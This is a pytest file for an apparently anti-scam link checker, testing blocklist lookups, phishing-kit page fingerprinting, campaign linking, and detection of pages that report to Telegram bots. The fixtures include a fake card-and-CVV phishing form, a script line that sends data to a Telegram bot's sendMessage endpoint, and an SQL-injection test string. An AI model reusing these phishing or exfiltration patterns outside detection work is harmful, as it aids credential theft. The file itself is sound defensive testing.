"""Cloudflare's blocklist, pages built from one scam kit, and pages that report to a Telegram bot."""

from __future__ import annotations

import sqlite3
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

import httpx
import pytest
from fastapi.testclient import TestClient

from app import service as service_module
from app.link import link_records
from app.link_sandbox import analyze_link_in_sandbox
from app.lookups import LookupService
from app.models import Cue, Indicator, MessageRecord
from app.sandbox_worker import parse_html_signals
from app.storage import ClueStore
from tests.test_audit_fixes import _app

BLOCKED = {"Status": 0, "Answer": [{"type": 1, "data": "0.0.0.0"}], "Comment": ["EDE(16): Censored"]}
FINE = {"Status": 0, "Answer": [{"type": 5, "data": "cdn.example."}, {"type": 1, "data": "203.0.113.9"}]}


class Net:
    """Stands in for every public lookup service and records which names were asked about."""

    def __init__(self, tmp_path: Path, *blocked: str, reply: Any = None, days_old: int = 400) -> None:
        self.asked: list[str] = []
        self.requests: list[httpx.Request] = []
        self.blocked = set(blocked)
        self.reply = reply
        self.days_old = days_old
        self.lookups = LookupService(
            cache_dir=tmp_path / "lookups", http_client=httpx.Client(transport=httpx.MockTransport(self._answer))
        )

    def _answer(self, request: httpx.Request) -> httpx.Response:
        if request.url.host == "rdap.org":
            when = (datetime.now(timezone.utc) - timedelta(days=self.days_old, hours=1)).isoformat()
            return httpx.Response(200, json={"events": [{"eventAction": "registration", "eventDate": when}]})
        if request.url.host != "security.cloudflare-dns.com":
            return httpx.Response(200, json=[])
        self.requests.append(request)
        name = request.url.params["name"]
        self.asked.append(name)
        if isinstance(self.reply, Exception):
            raise self.reply
        if self.reply is not None:
            return self.reply
        return httpx.Response(200, json=BLOCKED if name in self.blocked else FINE)


# ── Cloudflare's blocklist ────────────────────────────────────────────────────


def test_a_blocked_website_is_listed_and_only_its_name_is_sent(tmp_path: Path) -> None:
    net = Net(tmp_path, "evil-pay.top")
    found = net.lookups.feed_check("https://www.evil-pay.top/kyc?phone=9876543210")
    assert found["listed"] is True and found["feeds_checked"] == ["Cloudflare"]
    assert "9876543210" not in str(net.requests[0].url) and "kyc" not in str(net.requests[0].url)
    assert net.lookups.feed_check("acme.in")["listed"] is False
    assert net.asked == ["evil-pay.top", "acme.in"]


@pytest.mark.parametrize("name", ["hdfcbank.com", "netbanking.hdfcbank.com", "bit.ly", "wa.me", "shop.example", "10.0.0.5", "localhost", ""])
def test_known_sites_and_odd_names_are_never_asked_about(tmp_path: Path, name: str) -> None:
    net = Net(tmp_path, "hdfcbank.com", "netbanking.hdfcbank.com", "bit.ly", "wa.me")
    assert net.lookups.feed_check(name)["listed"] is False and net.asked == []


@pytest.mark.parametrize(
    "reply",
    [
        httpx.ConnectError("down"), httpx.Response(500), httpx.Response(200, text="<html>"), httpx.Response(200, json=[]),
        httpx.Response(200, json={"Answer": "x"}), httpx.Response(200, json={"Answer": None}), httpx.Response(200, json={}),
    ],
)
def test_a_blocklist_that_fails_never_breaks_or_flags_a_check(tmp_path: Path, reply: Any) -> None:
    net = Net(tmp_path, reply=reply)
    assert net.lookups.feed_check("acme.in")["listed"] is False
    assert analyze_link_in_sandbox("https://acme.in/", lookup_service=net.lookups, allow_live_passive=False).risk_level == "low"


def test_a_blocked_website_is_high_risk_and_says_who_blocks_it(tmp_path: Path) -> None:
    net = Net(tmp_path, "acme-news.in", days_old=4000)
    result = analyze_link_in_sandbox("https://acme-news.in/today", lookup_service=net.lookups, allow_live_passive=False)
    assert result.risk_level == "high" and result.blocked_by == "Cloudflare"
    assert "Cloudflare blocks acme-news[.]in as a harmful website." in result.red_flags


def test_a_blocked_stop_on_the_way_counts_too(tmp_path: Path) -> None:
    net = Net(tmp_path, "first-stop.in")
    opened = {
        "executed": True, "reachable": True, "status_code": 200, "final_url": "https://acme.in/", "signals": {},
        "redirect_chain": [{"hop": 0, "url": "https://first-stop.in/a"}, {"hop": 1, "url": "https://acme.in/"}],
    }
    result = analyze_link_in_sandbox(
        "https://first-stop.in/a", lookup_service=net.lookups, allow_live_passive=False, active_sandbox=True,
        active_runner=lambda *_, **__: opened,
    )
    assert sorted(net.asked) == ["acme.in", "first-stop.in"]
    assert result.risk_level == "high" and any("first-stop[.]in" in f for f in result.red_flags)


# ── Fingerprints of a page's build ────────────────────────────────────────────

KIT = """<html><head><title>{title}</title><link rel=stylesheet href="css/style.css?v={n}"><script src="js/app-{n}.js"></script></head>
<body><header><img src="logo{x}.png"></header><main><h1>{title}</h1><form action="post.php" method=post>
<label>Mobile</label><input name=mobile type=tel><label>Card</label><input name=card_number><input name=cvv type=password>
<input type=hidden name=csrf value="{n}"><select name=bank></select><button>Continue</button></form></main>
<footer><ul><li>Help</li></ul></footer></body></html>"""
OTHER = KIT.replace("name=mobile", "name=email").replace("<h1>", "<h2>").replace("style.css", "theme.css")


def _prints(html: str) -> set[str]:
    return set(parse_html_signals(html, "https://x.in/")["page_fingerprints"])


def test_copies_of_a_kit_match_whatever_they_are_called() -> None:
    first = _prints(KIT.format(title="Bank KYC", n="8812", x=""))
    assert len(first) == 2
    assert first == _prints(KIT.format(title="Power bill", n="4", x=""))
    assert first & _prints(KIT.format(title="Bank KYC", n="4", x="-new"))  # a file was renamed
    assert first & _prints(KIT.format(title="Bank KYC", n="4", x="").replace("<footer>", "<footer><h3>Call us</h3>"))
    assert not first & _prints(OTHER.format(title="Bank KYC", n="8812", x=""))


@pytest.mark.parametrize(
    "html",
    [
        "", "<p>This domain is for sale</p>", "<form><input type=email><input type=password></form>",
        # A news page with a search box, cookie choices, and a newsletter-free footer
        "<header><nav></nav></header><h1>News</h1>" + "<section><h2>A</h2><img src=a.png><table></table></section>" * 9
        + "<input name=q><input name=site_search><input type=checkbox name=cookies>",
        # The same WordPress login is used by millions of unrelated websites
        KIT.replace("post.php", "/wp-login.php"),
        KIT.replace("js/app-{n}.js", "viewer.mjs"),
    ],
)
def test_pages_with_nothing_special_have_no_fingerprint(html: str) -> None:
    assert _prints(html) == set()


def test_fingerprints_survive_hostile_pages() -> None:
    assert len(_prints("<form>" + "".join(f"<input name=\ud800a{chr(97 + i % 26) * (i % 90)}>" for i in range(5_000)))) <= 2
    parse_html_signals('<img src="http://[bad"><script src="//["></script><form action="http://[::1"><input name=a>', "https://x.in/")


def _open(html: str, url: str, tmp_path: Path, *, days_old: int = 60, copies: Any = None) -> Any:
    opened = {
        "executed": True, "reachable": True, "status_code": 200, "final_url": url,
        "redirect_chain": [{"hop": 0, "url": url}], "signals": parse_html_signals(html, url),
    }
    return analyze_link_in_sandbox(
        url, lookup_service=Net(tmp_path, days_old=days_old).lookups, allow_live_passive=False, active_sandbox=True,
        active_runner=lambda *_, **__: opened, find_copies=copies,
    )


LOGIN = OTHER.replace("name=card_number", "name=user").replace("name=cvv", "name=pass")


def test_a_copy_of_a_known_scam_page_is_riskier_but_only_on_a_young_site(tmp_path: Path) -> None:
    asked: list[Any] = []

    def copies(pages: list[str], site: str) -> list[str]:
        asked.append((len(pages), site))
        return ["low", "high"]

    page = LOGIN.format(title="Members", n="1", x="")
    assert _open(page, "https://login.acme-club.in/", tmp_path / "a").risk_level == "low"
    warned = _open(page, "https://login.acme-club.in/", tmp_path / "b", copies=copies)
    assert warned.risk_level == "medium" and any("built like one on another website" in f for f in warned.red_flags)
    assert asked == [(2, "acme-club.in")]
    # Scammers copy genuine sites, so the original must not be blamed for its copy
    assert _open(page, "https://login.acme-club.in/", tmp_path / "c", copies=copies, days_old=3000).risk_level == "low"
    assert _open(page, "https://login.acme-club.in/", tmp_path / "d", copies=lambda *_: ["medium"]).risk_level == "low"


def test_real_banks_leave_no_fingerprint_and_the_opener_is_not_trusted(tmp_path: Path) -> None:
    assert _open(KIT, "https://netbanking.hdfcbank.com/", tmp_path / "a").page_fingerprints == []
    signals = {"page_fingerprints": ["a" * 32, "x' OR 1=1", 7, "b" * 32, "c" * 32], "sends_to_telegram_bot": None}
    opened = {"executed": True, "reachable": True, "final_url": "https://acme.in/", "signals": signals}
    result = analyze_link_in_sandbox(
        "https://acme.in/", lookup_service=Net(tmp_path / "b").lookups, allow_live_passive=False, active_sandbox=True,
        active_runner=lambda *_, **__: opened,
    )
    assert result.page_fingerprints == ["a" * 32, "b" * 32]


# ── Pages that report to a Telegram bot ───────────────────────────────────────


def test_a_login_that_reports_to_a_telegram_bot_is_high_risk(tmp_path: Path) -> None:
    script = "<script>fetch('https://api.telegram.org/bot'+T+'/sendMessage')</script>"
    stolen = _open(f"<title>Mail</title><form><input type=password></form>{script}", "https://acme.in/", tmp_path / "a", days_old=3000)
    assert stolen.risk_level == "high" and any("Telegram chat" in f for f in stolen.red_flags)
    form = '<form action="https://api.telegram.org/bot123:abc/sendMessage"><input name=name></form>'
    assert _open(form, "https://acme.in/", tmp_path / "b", days_old=3000).risk_level == "medium"


def test_writing_about_telegram_bots_is_fine(tmp_path: Path) -> None:
    page = '<title>Bot tutorial</title><p>Call https://api.telegram.org/bot&lt;token&gt;/getMe</p><a href="https://t.me/acme">Chat</a>'
    assert _open(page, "https://acme.in/", tmp_path, days_old=3000).risk_level == "low"


# ── Joining messages in the graph ─────────────────────────────────────────────


def _message(mid: str, host: str, *cues: str) -> MessageRecord:
    return MessageRecord(
        id=mid, source_type="text", origin="real", language="en-IN", text=f"Open https://{host}/a",
        indicators=[Indicator(type="domain", value=host), Indicator(type="url", value=f"https://{host}/a")],
        cues=[Cue(type=c, quote="x", target=None) for c in cues],  # type: ignore[arg-type]
    )


def test_the_same_page_joins_messages_only_with_the_same_script() -> None:
    pages = {"U-001": {"f1": "one.in", "f2": "one.in"}, "U-002": {"f1": "two.in", "f2": "two.in"}}
    script = ("impersonation", "urgency", "payment_request")
    pair = [_message("U-001", "one.in", *script), _message("U-002", "two.in", *script)]
    joined = link_records(pair, pages_by_message=pages)
    assert [c.confidence for c in joined.campaigns] == ["Low"] and joined.campaigns[0].possible
    evidence = [e for e in joined.edges[0].evidence if e.kind == "same_page_build"]
    assert len(evidence) == 1 and "one.in and two.in" in evidence[0].detail
    assert link_records(pair).campaigns == []
    # Kits are sold to many people: the page alone, even with both fingerprints, is not enough
    quiet = [_message("U-001", "one.in", "urgency"), _message("U-002", "two.in", "threat")]
    assert link_records(quiet, pages_by_message=pages).campaigns == []


# ── The whole site ────────────────────────────────────────────────────────────

CUES = ("impersonation", "urgency", "payment_request")


def _site(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, net: Net, pages: dict[str, str]) -> tuple[Any, TestClient, list[str]]:
    opened: list[str] = []

    def runner(url: str, **_: Any) -> dict[str, Any]:
        opened.append(url)
        host = httpx.URL(url).host
        return {
            "executed": True, "reachable": True, "status_code": 200, "final_url": url,
            "redirect_chain": [{"hop": 0, "url": url}], "signals": parse_html_signals(pages.get(host, ""), url),
        }

    monkeypatch.setattr(service_module, "extract_cues", lambda *_a, **_k: [Cue(type=c, quote="now", target=None) for c in CUES])
    monkeypatch.setenv("CLUEHUNTER_ACTIVE_SANDBOX", "1")
    app = _app(tmp_path, active_sandbox_runner=runner, urlscan_http_client=net.lookups._external_client)
    svc = app.state.service
    svc.live_lookup = net.lookups
    # Rule-only answers are normally not kept. Keep them here, because these tests run without the AI.
    original = service_module.analyze_link_in_sandbox
    monkeypatch.setattr(
        service_module, "analyze_link_in_sandbox", lambda *a, **k: original(*a, **k).model_copy(update={"ai_analyzed": True})
    )
    return svc, TestClient(app), opened


def _send(client: TestClient, text: str, device: str = "device-one-0001") -> dict[str, Any]:
    reply = client.post(
        "/api/analyze", data={"consent": "true", "source_type": "text", "language": "en-IN", "text": text},
        headers={"X-Device-ID": device},
    )
    assert reply.status_code == 200, reply.text
    return reply.json()["record"]


def test_two_people_with_two_addresses_and_one_kit(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    pages = {"alpha-help.in": KIT.format(title="A", n="1", x=""), "beta-care.in": KIT.format(title="B", n="2", x="")}
    svc, client, _ = _site(tmp_path, monkeypatch, Net(tmp_path, days_old=20), pages)
    first = _send(client, "Your account closes today, pay at https://alpha-help.in/x")
    assert first["link_analyses"][0]["same_page_sites"] == 0
    second = _send(client, "Final notice, pay the fee at https://beta-care.in/y", device="device-two-0002")
    assert second["link_analyses"][0]["same_page_sites"] == 1
    assert "alpha-help" not in str(second["link_analyses"])
    assert second["campaign_id"] and [e["kind"] for e in second["edges"][0]["evidence"]][0] == "same_page_build"
    # Deleting one message forgets its page as well
    assert client.delete(f"/api/messages/{first['id']}", headers={"X-Device-ID": "device-one-0001"}).status_code == 200
    again = client.get(f"/api/messages/{second['id']}", headers={"X-Device-ID": "device-two-0002"}).json()
    assert again["link_analyses"][0]["same_page_sites"] == 0 and again["campaign_id"] is None


def test_a_site_blocked_later_turns_red_without_reopening_every_day(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    net = Net(tmp_path, days_old=4000)
    svc, client, opened = _site(tmp_path, monkeypatch, net, {})
    headers = {"X-Device-ID": "device-one-0001"}
    rec = _send(client, "See the photos at https://acme-photos.in/x")
    assert rec["link_analyses"][0]["risk_level"] != "high" and rec["has_unanalyzed_links"] is False
    digest = rec["link_analyses"][0]["target_sha256"]

    def a_day_passes() -> None:
        row = svc.store.get_link_analysis(digest)
        svc.store.update_link_payload(digest, row | {"blocklist_checked_at": "2020-01-01T00:00:00+00:00"})

    a_day_passes()
    assert client.get(f"/api/messages/{rec['id']}", headers=headers).json()["has_unanalyzed_links"] is True
    asked, visits = len(net.asked), len(opened)
    result = client.post(f"/api/messages/{rec['id']}/analyze-links", headers=headers, json={}).json()
    assert result["analyzed_now"] == 0 and len(net.asked) == asked + 1 and len(opened) == visits
    assert client.get(f"/api/messages/{rec['id']}", headers=headers).json()["has_unanalyzed_links"] is False

    a_day_passes()
    net.blocked.add("acme-photos.in")
    link = client.post(f"/api/messages/{rec['id']}/analyze-links", headers=headers, json={}).json()["links"][0]
    assert link["risk_level"] == "high" and link["blocked_by"] == "Cloudflare"
    assert client.get(f"/api/messages/{rec['id']}", headers=headers).json()["has_unanalyzed_links"] is False


def test_an_existing_database_gets_the_new_table(tmp_path: Path) -> None:
    path = tmp_path / "old.db"
    ClueStore(path)
    with sqlite3.connect(path) as conn:
        conn.execute("DROP TABLE link_pages")
        conn.execute("INSERT INTO link_analyses VALUES ('d1', 'https://a.in', 'active_sandbox', 'high', '{}', 'now')")
    store = ClueStore(path)
    assert store.list_shared_pages() == {} and store.find_page_copies(["f1"], site="a.in") == {}
    for digest, site, risk in (("d1", "a.in", "low"), ("d2", "b.in", "medium"), ("d3", "b.in", "high")):
        store.save_link_analysis(
            target_sha256=digest, normalized_target="x", sandbox_mode="active_sandbox", risk_level=risk, payload={},
            analyzed_at="now", site=site, page_fingerprints=["f1", "f2"],
        )
    assert store.find_page_copies(["f1", "f2"], site="a.in") == {"b.in": "high"}
    store.delete_link_analyses(["d2", "d3"])
    assert store.find_page_copies(["f1"], site="a.in") == {} and store.list_shared_pages() == {}
